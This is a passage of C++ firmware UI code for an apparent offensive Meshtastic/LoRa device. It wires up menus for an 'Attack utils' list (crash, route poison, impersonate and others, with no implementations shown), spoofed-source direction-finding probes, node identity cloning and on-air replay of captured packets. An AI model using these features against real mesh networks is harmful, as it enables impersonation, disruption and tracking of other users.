  addBack(page, settingsBackCb);
  lv_group_focus_obj(lv_obj_get_child(page, 0));
}
static void openBingo(lv_event_t *);
static void bingoToggleCb(lv_event_t *) { s_bingoOn = !s_bingoOn; bingoSave(); openBingo(nullptr); }
static void bingoApplyCb(lv_event_t *) {
  const char *t = lv_textarea_get_text(taBingoT);
  int v = atoi(t);  // atoi coerces garbage to 0 - reject anything but a plausible dBm
  bool num = t[0] == '-' || (t[0] >= '0' && t[0] <= '9');
  if (!num || v < -120 || v > 0) { screenNotify("threshold must be dBm, -120..0", true); return; }
  s_bingoThresh = v;
  bingoSave();
  showMenu();
}
static void openBingo(lv_event_t *) {
  s_utilsFocus = 1;  // "BINGO" in Utils
  page = newPage("BINGO");
  addBtn(page, s_bingoOn ? "BINGO: ON" : "BINGO: OFF", bingoToggleCb);
  char v[8];
  snprintf(v, sizeof(v), "%d", s_bingoThresh);
  taBingoT = txtField(page, "threshold dBm (e.g. -50)", v);
  addBtn(page, "Apply", bingoApplyCb);
  // Direct-contact beacon: our NodeInfo every 10 s with hop 0/0 - only DIRECT
  // neighbors hear it (nobody relays) and they answer with their own NodeInfo
  // (want_response), so close-range nodes surface in the Node DB + can BINGO.
  switchRow(page, "announce NodeInfo /10s (direct)", s_bingoBeacon, [](lv_event_t *e) {
    s_bingoBeacon = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    bingoSave();
  });
  // Reduce the beacon's PA power so only nodes right next to you hear it — a
  // tighter proximity ring than direct-only (hop 0) alone gives. Only affects
  // the beacon TX; every other transmit stays at full power.
  switchRow(page, "  beacon low power (proximity)", s_bingoLowPwr, [](lv_event_t *e) {
    s_bingoLowPwr = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    bingoSave();
  });
  switchRow(page, "any direct packet (no threshold)", s_bingoAny, [](lv_event_t *e) {
    s_bingoAny = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    bingoSave();
  });
  if (s_bingoHistCount) {  // persistent history (RAM ring; SD gets a copy)
    fieldLabel(page, "recent BINGOs (time  node  rssi  pos)");
    int start = s_bingoHistCount > 8 ? s_bingoHistCount - 8 : 0;
    for (int i = start; i < s_bingoHistCount; i++) {
      char row[80];
      bingoHistFmt(s_bingoHist[(s_bingoHistHead - s_bingoHistCount + i + BINGO_HIST) % BINGO_HIST],
                   row, sizeof(row));
      infoRow(page, row);
    }
  } else {
    infoRow(page, "(no BINGOs yet)");
  }
  addBack(page, utilsBackCb);
  lv_group_focus_obj(lv_obj_get_child(page, 0));
}
// ---- Direction finding ------------------------------------------------------
static lv_obj_t *taDfId, *taDfChan;
static uint32_t s_dfTgtPick = 0, s_dfSrc = 0;  // node typeahead targets (target / spoof source)
static void openDF(lv_event_t *);
static void dfProbeToggleCb(lv_event_t *e) {
  dfSetProbe(lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED));
}
static void openDFView() {
  page = newPage("Direction Find");
  char nm[40];
  uint32_t t = dfTarget();
  if (!nodeDbName(t, nm, sizeof(nm))) snprintf(nm, sizeof(nm), "!%08x", (unsigned)t);
  infoRow(page, nm);  // target name - a focus stop so it can be scrolled into view
  dfRssiLbl = infoRow(page, "-- dBm  (waiting)");  // ticked live in screenService
  // Live RSSI-vs-time line: sweep the antenna and watch the trace rise/fall.
  // Read-only (not in the focus group) so it never traps the encoder.
  dfChart = lv_chart_create(page);
  lv_obj_set_width(dfChart, lv_pct(100));
  lv_obj_set_height(dfChart, 92);
  lv_obj_clear_flag(dfChart, LV_OBJ_FLAG_SCROLLABLE);
  lv_chart_set_type(dfChart, LV_CHART_TYPE_LINE);
  lv_chart_set_point_count(dfChart, 48);
  lv_chart_set_range(dfChart, LV_CHART_AXIS_PRIMARY_Y, -120, -20);  // dBm window
  lv_chart_set_div_line_count(dfChart, 5, 0);
  lv_obj_set_style_size(dfChart, 0, LV_PART_INDICATOR);  // line only, no point dots
  lv_obj_set_style_bg_color(dfChart, thm(C_BG2), 0);
  lv_obj_set_style_border_width(dfChart, 0, 0);
  dfSeries = lv_chart_add_series(dfChart, thm(C_ACCENT), LV_CHART_AXIS_PRIMARY_Y);
  lv_chart_set_all_value(dfChart, dfSeries, LV_CHART_POINT_NONE);  // empty until first reading
  // Relabel in place (never rebuild the page) so the encoder keeps its focus.
  switchRow(page, "probe (off = passive; may crash buggy nodes)", dfProbe(), dfProbeToggleCb);
  // DF is always direct-only (hop 0): a relayed reply gives no direction, so there
  // is no hop-limit control — the probe never leaves the direct RF neighborhood.
  addBtn(page, "Stop", [](lv_event_t *) { dfSetActive(false); audioStop(); openDF(nullptr); });
  addBack(page, [](lv_event_t *) { dfSetActive(false); audioStop(); openUtils(nullptr); });
  lv_group_focus_obj(lv_obj_get_child(page, 0));  // start at the top so name + RSSI are visible
}
static void dfStartCb(lv_event_t *) {
  dfSetSource(s_dfSrc);  // spoofed source (0 = default) from its typeahead
  // Target: the manual id/chan fields are the source of truth — the target
  // typeahead fills them on pick, and they accept a hand-typed id too.
  uint32_t num = strtoul(lv_textarea_get_text(taDfId), nullptr, 16);
  uint8_t chan = (uint8_t)strtoul(lv_textarea_get_text(taDfChan), nullptr, 16);
  if (num) { dfSetTarget(num, chan); dfSetActive(true); openDFView(); }
  else screenNotify("pick a node, or enter a target id (hex)", true);  // was a silent no-op
}
// Picking a TARGET prefills the manual id + channel from that target's Node DB
// entry (the channel it was heard on). The spoof-source dropdown must NOT touch
// the channel — a probe rides the *target's* channel, not the impersonated node's.
// Picking a target in the typeahead mirrors its id + last-heard channel into the
// manual fields below (which stay the source of truth at Start). The spoof-source
// picker must NOT touch the channel - a probe rides the *target's* channel.
static void dfTargetFill(uint32_t num) {
  uint8_t chan = 0;
  int n = nodeDbCount();
  for (int i = 0; i < n; i++) {
    uint32_t x;
    uint8_t c;
    if (nodeDbAt(i, &x, nullptr, 0, &c) && x == num) { chan = c; break; }
  }
  char tid[12], tch[8];
  snprintf(tid, sizeof(tid), "%08x", (unsigned)num);
  snprintf(tch, sizeof(tch), "%02x", chan);
  if (taDfId) lv_textarea_set_text(taDfId, tid);
  if (taDfChan) lv_textarea_set_text(taDfChan, tch);
}
static void openDF(lv_event_t *) {
  s_utilsFocus = 0;  // "Direction Find" in Utils
  page = newPage("Direction Find");
  // Prefill manual id/channel from the last target so leaving + returning keeps
  // them, and the target typeahead shows it selected. The manual fields are the
  // source of truth at Start.
  char tid[12] = "", tch[8] = "";
  if (dfTarget()) { snprintf(tid, sizeof(tid), "%08x", (unsigned)dfTarget()); snprintf(tch, sizeof(tch), "%02x", dfTargetChan()); }
  s_dfTgtPick = dfTarget();
  NodeTA *taDf = nodeTypeahead(page, "target (node db, or type id below)", &s_dfTgtPick, "(manual entry)");
  taDf->onPick = dfTargetFill;  // pick -> fill the manual id + channel
  s_dfSrc = dfSource();
  nodeTypeahead(page, "spoof source (real node = safe probe)", &s_dfSrc, "(default)");
  taDfId = txtField(page, "manual id (hex)", tid);
  lv_textarea_set_placeholder_text(taDfId, "node id, 8 hex digits");
  taDfChan = txtField(page, "channel hash (hex)", tch);
  lv_textarea_set_placeholder_text(taDfChan, "e.g. 0x08 (LongFast)");
  switchRow(page, "probe (off = passive; may crash buggy nodes)", dfProbe(), dfProbeToggleCb);
  {
    char iv[28];
    snprintf(iv, sizeof(iv), "interval: %u.%us", (unsigned)(dfPeriod() / 1000),
             (unsigned)((dfPeriod() % 1000) / 100));
    addBtn(page, iv, [](lv_event_t *e) {  // configurable before Start
      uint32_t p = dfPeriod();
      p = p >= 10000 ? 500 : p >= 5000 ? 10000 : p >= 2000 ? 5000 : p >= 1000 ? 2000 : 1000;
      dfSetPeriod(p);
      char ii[28];
      snprintf(ii, sizeof(ii), "interval: %u.%us", (unsigned)(dfPeriod() / 1000),
               (unsigned)((dfPeriod() % 1000) / 100));
      lv_label_set_text(lv_obj_get_child(lv_event_get_target(e), 0), ii);
    });
  }
  addBtn(page, "Start", dfStartCb);
  addBack(page, utilsBackCb);
  lv_group_focus_obj(taDf->filter);
}

static void openSdCap(lv_event_t *);
// Destructive-format confirm gate. Format wipes the card no matter what, so it
// never fires on a single tap - this second screen is the confirmation.
static void openSdFormatConfirm(lv_event_t *) {
  page = newPage("Format microSD");
  infoRow(page, LV_SYMBOL_WARNING " Format SD card?");
  infoRow(page, "ERASES everything on it.");
  addBtn(page, LV_SYMBOL_SD_CARD " Format (FAT32)", [](lv_event_t *) {
    bool ok = sdcapFormat();  // runs here on the UI task (WDT held off inside); ~seconds
    screenNotify(ok ? "card formatted (FAT32)" : "format failed (no card?)", !ok);
    openSdCap(nullptr);  // rebuild with the freshly-mounted card
  });
  addBtn(page, "Cancel", [](lv_event_t *) { openSdCap(nullptr); });
  addBack(page, [](lv_event_t *) { openSdCap(nullptr); });
  focusIdx(3);  // default to Cancel - Format is the deliberate choice
                // (group order: header, info x2, Format, Cancel, Back; focusIdx skips the header)
}
static lv_obj_t *taCapName = nullptr;  // capture name field ("" -> auto cap-NNNN)
// Tap a previous capture -> play it back. The mode toggle below picks whether
// that means replay on-air (re-TX) or load into the bus as RX (analyze, no TX).
static bool s_sdLoadMode = false;  // false = replay (on-air), true = load (as RX)
static void capReplayCb(lv_event_t *e) {
  const char *name = (const char *)lv_obj_get_user_data(lv_event_get_current_target(e));
  if (name) { if (s_sdLoadMode) sdcapLoad(name); else sdcapReplay(name); }
  openSdCap(nullptr);  // rebuild to show the playback state
}
static void sdModeToggleCb(lv_event_t *) { s_sdLoadMode = !s_sdLoadMode; openSdCap(nullptr); }
static void capStartCb(lv_event_t *) {
  if (sdcapCapturing()) sdcapStopCapture();
  else {
    const char *nm = taCapName ? lv_textarea_get_text(taCapName) : "";
    const char *started = sdcapStartCapture(nm);
    if (!started && nm[0]) screenNotify("name taken / bad name - not started", true);
  }
  openSdCap(nullptr);  // rebuild to reflect the new state
}
static void openSdCap(lv_event_t *) {
  s_setFocus = 4;  // "Storage" in the Settings menu
  page = newPage("microSD");
  char l[48];
  if (!sdcapPresent()) {
    infoRow(page, "no card / not mounted");
  } else {
    snprintf(l, sizeof(l), "%s  %u frames", sdcapCapturing() ? "CAPTURING" : "idle",
             (unsigned)sdcapCount());
    infoRow(page, l);
    if (sdcapLastFile()[0]) {
      snprintf(l, sizeof(l), "last: %s", sdcapLastFile());
      infoRow(page, l);
    }
    if (sdcapReplaying()) infoRow(page, s_sdLoadMode ? "loading..." : "replaying...");
    // Named flows: blank = auto cap-NNNN; a name makes /cap-<name>.hmc.
    taCapName = txtField(page, "capture name (blank = auto)", "");
    addBtn(page, sdcapCapturing() ? "Stop capture" : "Start capture", capStartCb);
    // Playback mode: tapping a capture below either re-TXes it on-air (replay) or
    // injects it into the bus as RX (load) for analysis without transmitting.
    addBtn(page, s_sdLoadMode ? "Mode: LOAD (as RX)" : "Mode: REPLAY (on-air)", sdModeToggleCb);
    // Previous captures on the card, newest first; tap = the mode above.
    static char names[12][32];  // static: rows reference them via user_data
    int nf = sdcapList(names, 12);
    if (nf) {
      fieldLabel(page, s_sdLoadMode ? "previous captures (tap = load as RX)" : "previous captures (tap = replay on-air)");
      for (int i = 0; i < nf; i++) {
        lv_obj_t *b = addBtn(page, names[i] + 1, capReplayCb);  // strip leading /
        lv_obj_set_user_data(b, (void *)names[i]);
      }
    }
  }
  addBtn(page, "Format card", openSdFormatConfirm);  // works even if unmounted
  addBack(page, settingsBackCb);
  focusIdx(0);
}
static void openRelay(lv_event_t *) {
  s_utilsFocus = 2;  // "Relay" in the Utils submenu
  page = newPage("Relay");
  char l[48];
  snprintf(l, sizeof(l), "relay: %s", relayActive() ? "ON" : "off");
  infoRow(page, l);
  snprintf(l, sizeof(l), "forwarded: %u", (unsigned)relayForwarded());
  s_relayCntLbl = infoRow(page, l);  // ticked live in screenService
  addBtn(page, relayActive() ? "Stop relaying" : "Start relaying", [](lv_event_t *) {
    relaySetActive(!relayActive());
    relaySave();       // persists - the relay is a background service now
    openRelay(nullptr);  // rebuild to reflect the new state
  });
  addBack(page, utilsBackCb);
  focusIdx(0);
}
// Utils - non-offensive tools. Attack utils - the offensive ones (gated by
// confirm modals on their own pages). Meshtastic settings lives in openMesh.
static void openUtils(lv_event_t *) {
  s_rootFocus = 0;  // "Utils" - first in the root menu
  page = newListPage("Utils");
  listItem(page, LV_SYMBOL_GPS, "Direction Find", openDF);
  listItem(page, LV_SYMBOL_BELL, "BINGO", openBingo);
  listItem(page, LV_SYMBOL_REFRESH, "Relay", openRelay);
  listItem(page, LV_SYMBOL_ENVELOPE, "Chat", openChat);
  listBack(page, onBack);
  focusIdx(s_utilsFocus);
}
static void openAttack(lv_event_t *) {
  s_rootFocus = 1;  // "Attack utils" in the root menu
  page = newListPage("Attack utils");
  listItem(page, LV_SYMBOL_WARNING, "Node Blast", openBlast);
  listItem(page, LV_SYMBOL_EYE_OPEN, "Impersonate", openImpersonate);
  listItem(page, LV_SYMBOL_WARNING, "Crash", openTrkill);
  listItem(page, LV_SYMBOL_ENVELOPE, "Ghost ACK", openGhostAck);
  listItem(page, LV_SYMBOL_SHUFFLE, "Route Poison", openRoutePoison);
  listItem(page, LV_SYMBOL_WARNING, "Squat", openSquat);
  listItem(page, LV_SYMBOL_EYE_CLOSE, "Covert", openCovert);
  listBack(page, onBack);
  focusIdx(s_attackFocus);
}
// ---- per-node actions (tap a Node DB row) ------------------------------------
// Node DB is searchable/paginated, and every attack/util page has its own node
// typeahead, so the only per-node action left here is cloning that identity.
static int s_ndbSel = -1;       // row index the open action modal refers to
static void ndbCloneCb(lv_event_t *) {  // adopt this node's identity as our OWN
  modalClose();
  hackmesh_Identity id = hackmesh_Identity_init_zero;
  char lng[41], sht[9];
  if (!nodeDbAtFull(s_ndbSel, &id.id, lng, sizeof(lng), sht, sizeof(sht))) return;
  strlcpy(id.long_name, lng, sizeof(id.long_name));
  strlcpy(id.short_name, sht, sizeof(id.short_name));
  postCmd(CMD_SET_IDENTITY, hackmesh_Identity_fields, id);  // persists on the loop task
  showMenu();  // done; open Meshtastic settings > Identity to verify the adopted id/names
}
// The row's user_data holds the node index; tapping opens the action chooser
// (an overlay like the quick menu - the page underneath stays put).
static void nodeRowCb(lv_event_t *e) {
  s_ndbSel = (int)(intptr_t)lv_obj_get_user_data(lv_event_get_current_target(e));
  char nm[48], cap[80];
  uint32_t num = 0;
  nodeDbAtFull(s_ndbSel, &num, nm, sizeof(nm), nullptr, 0);
  snprintf(cap, sizeof(cap), "%s  !%08x", nm, (unsigned)num);

  if (s_modal) modalClose();
  s_modal = lv_obj_create(lv_layer_top());
  lv_obj_remove_style_all(s_modal);
  modalGeometry(s_modal);
  lv_obj_set_style_bg_color(s_modal, lv_color_hex(0x000000), 0);
  lv_obj_set_style_bg_opa(s_modal, LV_OPA_70, 0);
  lv_obj_add_flag(s_modal, LV_OBJ_FLAG_CLICKABLE);
  lv_obj_add_event_cb(s_modal, modalCancelCb, LV_EVENT_CLICKED, NULL);  // tap outside = close
  lv_obj_set_flex_flow(s_modal, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_flex_align(s_modal, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER, LV_FLEX_ALIGN_CENTER);

  lv_obj_t *card = lv_obj_create(s_modal);
  lv_obj_set_width(card, lv_pct(90));
  lv_obj_set_height(card, LV_SIZE_CONTENT);
  lv_obj_set_style_bg_color(card, thm(C_BG), 0);
  lv_obj_set_style_border_color(card, thm(C_ACCENT2), 0);
  lv_obj_set_style_border_width(card, 2, 0);
  lv_obj_set_style_radius(card, 10, 0);
  lv_obj_set_flex_flow(card, LV_FLEX_FLOW_COLUMN);
  lv_obj_set_style_pad_all(card, 10, 0);
  lv_obj_set_style_pad_row(card, 8, 0);
  lv_obj_clear_flag(card, LV_OBJ_FLAG_SCROLLABLE);
  lv_obj_t *ttl = lv_label_create(card);
  lv_label_set_text(ttl, cap);
  lv_obj_set_style_text_color(ttl, thm(C_ACCENT2), 0);

  s_modalGroup = lv_group_create();
  // No "Use for attacks/utils" prefill anymore: every attack/util page has its own
  // node typeahead, so you just search the node there directly. Clone stays.
  lv_obj_t *first = modalBtn(card, LV_SYMBOL_COPY " Clone identity", ndbCloneCb);
  modalBtn(card, LV_SYMBOL_CLOSE " Cancel", modalCancelCb);
  if (s_encIndev) lv_indev_set_group(s_encIndev, s_modalGroup);
  if (s_kbIndev) lv_indev_set_group(s_kbIndev, s_modalGroup);
  lv_group_focus_obj(first);
}
static void openNodeDb(lv_event_t *);
static void openNdbClearConfirm(lv_event_t *);
static int s_ndbOff = 0;  // Node DB page offset - each row is a heavy lv_btn, so
                          // the ~1000-entry table is paginated (50/page) to keep
                          // the internal heap from overflowing and rebooting.
static char s_ndbFilter[24] = "";   // search query (name / short / id substring)
static lv_obj_t *taNdbFilter = nullptr;
// Node DB paging rebuilds a heavy 50-button page. Rebuilding from a button's own
// click event means newPage() builds the new page while the old one is still
// pending an async delete -> ~100 lv_btns at once -> heap OOM -> reboot. So the
// in-page controls just SET this flag; screenService() tears the old page down
// synchronously (safe: not inside a widget event) and rebuilds - never 2x.
static bool s_ndbRebuild = false;

// Case-insensitive: does the query occur in this node's long+short name or id?
static bool ndbMatch(const char *q, const char *lng, const char *sht, uint32_t num) {
  if (!q[0]) return true;
  char hay[80], needle[24];
  snprintf(hay, sizeof(hay), "%s %s !%08x", lng, sht, (unsigned)num);
  for (char *p = hay; *p; p++) if (*p >= 'A' && *p <= 'Z') *p += 32;
  size_t i = 0;
  for (; q[i] && i < sizeof(needle) - 1; i++) needle[i] = (q[i] >= 'A' && q[i] <= 'Z') ? q[i] + 32 : q[i];
  needle[i] = 0;
  return strstr(hay, needle) != nullptr;
}
static void openNodeDb(lv_event_t *) {
  s_meshFocus = 3;  // "Node DB" in the Meshtastic settings submenu
  page = newPage("Node DB");
  int n = nodeDbCount();
  const int PAGE = 50;
  if (s_ndbOff < 0) s_ndbOff = 0;

  lv_obj_t *hdr = fieldLabel(page, "");  // filled once we know the match totals
  taNdbFilter = txtField(page, "search (name / id)", s_ndbFilter);
  addBtn(page, LV_SYMBOL_KEYBOARD " Search", [](lv_event_t *) {
    strlcpy(s_ndbFilter, lv_textarea_get_text(taNdbFilter), sizeof(s_ndbFilter));
    s_ndbOff = 0;
    s_ndbRebuild = true;  // deferred rebuild (see s_ndbRebuild) - not from this event
  });
  if (s_ndbFilter[0])
    addBtn(page, LV_SYMBOL_CLOSE " Clear filter", [](lv_event_t *) { s_ndbFilter[0] = 0; s_ndbOff = 0; s_ndbRebuild = true; });

  // Walk the whole table; count matches and render only the current 50-window.
  char nm[40], lng[41], sht[9], l[96];
  int matchIdx = 0, rendered = 0;
  for (int i = 0; i < n; i++) {
    uint32_t num = 0; uint8_t ch = 0;
    nodeDbAt(i, &num, nm, sizeof(nm), &ch);
    nodeDbAtFull(i, nullptr, lng, sizeof(lng), sht, sizeof(sht));
    if (!ndbMatch(s_ndbFilter, lng, sht, num)) continue;
    if (matchIdx >= s_ndbOff && rendered < PAGE) {
      snprintf(l, sizeof(l), LV_SYMBOL_RIGHT " %s  !%08x  ch:%02x", nm, (unsigned)num, ch);
      lv_obj_t *b = addBtn(page, l, nodeRowCb);  // tap = action chooser (attack / clone)
      lv_obj_set_user_data(b, (void *)(intptr_t)i);  // absolute index (for the action)
      rendered++;
    }
    matchIdx++;
  }
  int total = matchIdx;
  if (s_ndbOff >= total) s_ndbOff = 0;  // clamp (filter narrowed / DB cleared)
  char h[64];
  if (!n) snprintf(h, sizeof(h), "(no nodes heard yet)");
  else if (!total) snprintf(h, sizeof(h), "no match for \"%s\"", s_ndbFilter);
  else snprintf(h, sizeof(h), "newest first · tap to clone  (%d-%d of %d%s)", s_ndbOff + 1,
                s_ndbOff + rendered, total, s_ndbFilter[0] ? " matches" : "");
  lv_label_set_text(hdr, h);

  if (s_ndbOff > 0)
    addBtn(page, LV_SYMBOL_LEFT " Prev 50", [](lv_event_t *) { s_ndbOff -= 50; if (s_ndbOff < 0) s_ndbOff = 0; s_ndbRebuild = true; });
  if (s_ndbOff + rendered < total)
    addBtn(page, LV_SYMBOL_RIGHT " Next 50", [](lv_event_t *) { s_ndbOff += 50; s_ndbRebuild = true; });
  if (n) addBtn(page, LV_SYMBOL_TRASH " Clear Node DB", openNdbClearConfirm);
  addBack(page, meshBackCb);
  focusIdx(0);
}
// Fresh entry from the Meshtastic menu starts unfiltered at page 0.
static void openNodeDbMenu(lv_event_t *e) { s_ndbOff = 0; s_ndbFilter[0] = 0; openNodeDb(e); }
// Clear the DEVICE NodeDB (RAM + SD) - destructive, so gate behind a confirm.
static void openNdbClearConfirm(lv_event_t *) {
  page = newPage("Clear Node DB");
  char l[48];
  snprintf(l, sizeof(l), "Clear all %d nodes? (RAM + SD)", nodeDbCount());
  fieldLabel(page, l);
  addBtn(page, LV_SYMBOL_TRASH " Yes, clear", [](lv_event_t *) {
    controlPostBody(CMD_NODEDB_CLEAR, nullptr, 0);  // loop task wipes RAM+SD, re-broadcasts empty
    s_ndbOff = 0; s_ndbFilter[0] = 0;
    openMesh(nullptr);  // leave the list so we don't render a stale (pre-clear) count
  });
  addBtn(page, LV_SYMBOL_LEFT " Cancel", openNodeDb);
  addBack(page, openNodeDb);
  focusIdx(2);  // default focus on Cancel, not the destructive button
}
// Hop limit - a global for every packet WE craft (blast/impersonate/chat/
// nodeinfo). DF keeps its own hop for probes. Persisted via CMD_SET_CONFIG.
static void applyHopCb(lv_event_t *) {
  cmdConfig(config.region, config.modem, config.radio, (uint8_t)lv_dropdown_get_selected(ddHop));
  openMesh(nullptr);
}
static void openHop(lv_event_t *) {
  s_meshFocus = 5;  // "Hop limit" in the Meshtastic settings menu
  page = newPage("Hop limit");
  fieldLabel(page, "hop limit for crafted packets");
  fieldLabel(page, "(blast / impersonate / chat / nodeinfo - DF has its own)");
  ddHop = lv_dropdown_create(page);
  lv_dropdown_set_options(ddHop, "0\n1\n2\n3\n4\n5\n6\n7");
  lv_dropdown_set_selected(ddHop, config.hop <= 7 ? config.hop : 3);
  fullWidth(ddHop);
  focusable(ddHop);
  addBtn(page, LV_SYMBOL_OK " Apply", applyHopCb);
  addBack(page, meshBackCb);
  lv_group_focus_obj(ddHop);
}
static void openMesh(lv_event_t *) {
  s_rootFocus = 4;  // "Meshtastic settings" in the root menu
  page = newListPage("Meshtastic settings");
  listItem(page, LV_SYMBOL_WIFI, "Radio", openRadio);
  listItem(page, LV_SYMBOL_LIST, "Channels", openChannels);
  listItem(page, LV_SYMBOL_SETTINGS, "Keys", openKeys);
  listItem(page, LV_SYMBOL_DIRECTORY, "Node DB", openNodeDbMenu);
  listItem(page, LV_SYMBOL_EDIT, "Identity", openIdentity);
  listItem(page, LV_SYMBOL_LOOP, "Hop limit", openHop);
  listBack(page, onBack);
  focusIdx(s_meshFocus);
}
// Volume: apply live, persist, and play a short test blip at the new level so you
// can hear it. screenService() silences the blip after s_volTestUntil.
static void volSliderCb(lv_event_t *e) {
  int v = lv_slider_get_value(lv_event_get_target(e));
  audioSetVolume((uint8_t)v);
  { Preferences p; if (p.begin("hm-scr", false)) { p.putUChar("vol", (uint8_t)v); p.end(); } }
  if (s_volLbl) lv_label_set_text_fmt(s_volLbl, "Volume: %d", v);
  audioBegin();
  audioTone(784);                    // audible test at the new volume
  s_volTestUntil = millis() + 200;   // ...silenced shortly after in screenService
}
// Brightness: apply live (0..255 backlight) + persist.
static void brightSliderCb(lv_event_t *e) {
  int v = lv_slider_get_value(lv_event_get_target(e));
  s_brightness = (uint8_t)v;
  gfx.setBrightness(s_brightness);
  brightnessSave();
  if (s_brightLbl) lv_label_set_text_fmt(s_brightLbl, "Brightness: %d", v);
}
#if defined(BOARD_HAS_GT911)
// GT911 touch calibration: draw a target in each corner, the user taps them, and
// LovyanGFX derives the raw->screen mapping. The result is persisted so a tap on
// the far edge (e.g. the chat Send button) lands where you expect. Blocks the UI
// briefly (interactive); done from a System button, not at boot.
static void doTouchCalibrate(lv_event_t *) {
  uint16_t cal[8];
  xSemaphoreTake(spiLock(), portMAX_DELAY);
  gfx.fillScreen(0x0000);
  gfx.setTextColor(0xFFFFu);
  gfx.setCursor(6, 6);
  gfx.print("Tap each corner target");
  gfx.calibrateTouch(cal, 0xFFFFu, 0x0000u, 20);  // white targets on black, size 20
  gfx.setTouchCalibrate(cal);
  xSemaphoreGive(spiLock());
  { Preferences p; if (p.begin("hm-scr", false)) { p.putBytes("touchcal", cal, sizeof(cal)); p.end(); } }
  lv_obj_invalidate(lv_scr_act());  // repaint the LVGL UI over our raw drawing
  showMenu();
}
#endif
// A caption + lv_bar meter (pct of 0..100). The caption is the focus/scroll
// stop; the bar itself is inert.
static void meterRow(lv_obj_t *parent, const char *caption, int pct, lv_color_t color) {
  fieldLabel(parent, caption);
  lv_obj_t *b = lv_bar_create(parent);
  lv_bar_set_range(b, 0, 100);
  lv_bar_set_value(b, pct < 0 ? 0 : pct > 100 ? 100 : pct, LV_ANIM_OFF);
  lv_obj_set_width(b, LV_PCT(100));
  lv_obj_set_height(b, 10);
  lv_obj_set_style_bg_color(b, thm(C_LINE), 0);
  lv_obj_set_style_bg_opa(b, LV_OPA_COVER, LV_PART_INDICATOR);
  lv_obj_set_style_bg_color(b, color, LV_PART_INDICATOR);
}
static void openSystem(lv_event_t *);
static void sysBackCb(lv_event_t *) { openSystem(nullptr); }
static int s_sysFocus = 0;
// Settings > System > Device info - live usage meters + charger ground truth.
static void openSysRes(lv_event_t *) {
  s_sysFocus = 0;
  page = newPage("Device info");
  char l[96];
  infoRow(page, "build " HACKMESH_GIT_HASH);  // git commit this firmware was built from
  { uint32_t freeKb = ESP.getFreeHeap() / 1024, totKb = ESP.getHeapSize() / 1024;
    uint32_t usedKb = totKb - freeKb;
    snprintf(l, sizeof(l), "heap - %u%% used (%u / %u KB)", (unsigned)(usedKb * 100 / (totKb ? totKb : 1)),
             (unsigned)usedKb, (unsigned)totKb);
    meterRow(page, l, (int)(usedKb * 100 / (totKb ? totKb : 1)), thm(C_PINK)); }
  if (ESP.getPsramSize()) {
    uint32_t freeKb = ESP.getFreePsram() / 1024, totKb = ESP.getPsramSize() / 1024;
    uint32_t usedKb = totKb - freeKb;
    snprintf(l, sizeof(l), "psram - %u%% used (%u / %u KB)", (unsigned)(usedKb * 100 / totKb),
             (unsigned)usedKb, (unsigned)totKb);
    meterRow(page, l, (int)(usedKb * 100 / totKb), thm(C_ACCENT2));
  }
  Power pw = powerRead();
  if (pw.present) {
    snprintf(l, sizeof(l), "battery - %u%% (%u mV, %s %d mA, %d C)", pw.soc, pw.mv,
             pw.charging ? "+" : "", pw.currentMa, pw.tempC);
    meterRow(page, l, pw.soc, thm(C_ACCENT));
    // Raw BQ25896 charger state - ground truth for "is it actually charging?".
    ChargerStatus cs = powerChargerStatus();
    if (cs.present) {
      static const char *VB[] = {"none", "USB-SDP", "USB-CDP", "USB-DCP", "?", "adapter", "nonstd", "OTG"};
      static const char *CH[] = {"idle", "pre-chg", "fast-chg", "done"};
      lv_obj_t *t = kvTable(page);
      int r = 0;
      kvRow(t, r++, "vbus", VB[cs.vbusStat & 7]);
      snprintf(l, sizeof(l), "%s  pgood:%d", CH[cs.chrgStat & 3], cs.powerGood);
      kvRow(t, r++, "charge", l);
      snprintf(l, sizeof(l), "0x%02X", cs.fault);
      kvRow(t, r++, "fault", l);
        }
  }
#if defined(BOARD_HAS_PMU)
  // Fuel-gauge stuck below 100% on a full pack -> reset its learned calibration.
  addBtn(page, "Reset battery gauge cal", [](lv_event_t *) {
    confirmModal(LV_SYMBOL_WARNING " Reset fuel-gauge calibration?\n"
                 "Resets the BQ27220 - SoC re-estimates from voltage. Charge to full, "
                 "then run it flat once so it re-learns capacity.",
                 [](lv_event_t *) {
                   powerGaugeReset();
                   screenNotify("gauge reset - charge full, then cycle", false);
                 });
  });
#endif
  addBack(page, sysBackCb);
}
// Settings > Display - brightness, keyboard light, touch calibration.
static void openDisplay(lv_event_t *) {
  s_setFocus = 1;  // "Display" in the Settings menu
  page = newPage("Display");
  // Screen brightness 5..255 backlight - applies live.
  s_brightLbl = fieldLabel(page, "");
  lv_label_set_text_fmt(s_brightLbl, "Brightness: %d", s_brightness);
  lv_obj_t *bri = lv_slider_create(page);
  lv_slider_set_range(bri, 5, 255);
  lv_slider_set_value(bri, s_brightness, LV_ANIM_OFF);
  lv_obj_set_width(bri, LV_PCT(100));  // slider: full width but NOT the card row style
  lv_obj_add_event_cb(bri, brightSliderCb, LV_EVENT_VALUE_CHANGED, NULL);
  focusable(bri);
  // Dark Dracula / light palette swap - persists, re-skins, lands back on the
  // menu (same effect as POST /api/theme).
  switchRow(page, "Light theme", s_lightTheme, [](lv_event_t *e) {
    s_lightTheme = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    themeSave();
    themeApply();
  });
  // Auto screen-sleep: an on/off toggle plus the idle duration. Any input (or a
  // notification) wakes it.
  switchRow(page, "Auto screen sleep", s_sleepOn, [](lv_event_t *e) {
    s_sleepOn = lv_obj_has_state(lv_event_get_target(e), LV_STATE_CHECKED);
    sleepMsSave();
  });
  fieldLabel(page, "Sleep after");
  lv_obj_t *dd = lv_dropdown_create(page);
  lv_dropdown_set_options(dd, "15 s\n30 s\n1 min\n2 min\n5 min");
  { static const uint32_t o[] = {15000, 30000, 60000, 120000, 300000};
    uint8_t sel = 1;
    for (uint8_t i = 0; i < 5; i++) if (o[i] == s_sleepMs) sel = i;
    lv_dropdown_set_selected(dd, sel); }
  fullWidth(dd);
  lv_obj_add_event_cb(dd, [](lv_event_t *e) {
    static const uint32_t o[] = {15000, 30000, 60000, 120000, 300000};
    uint8_t i = lv_dropdown_get_selected(lv_event_get_target(e));
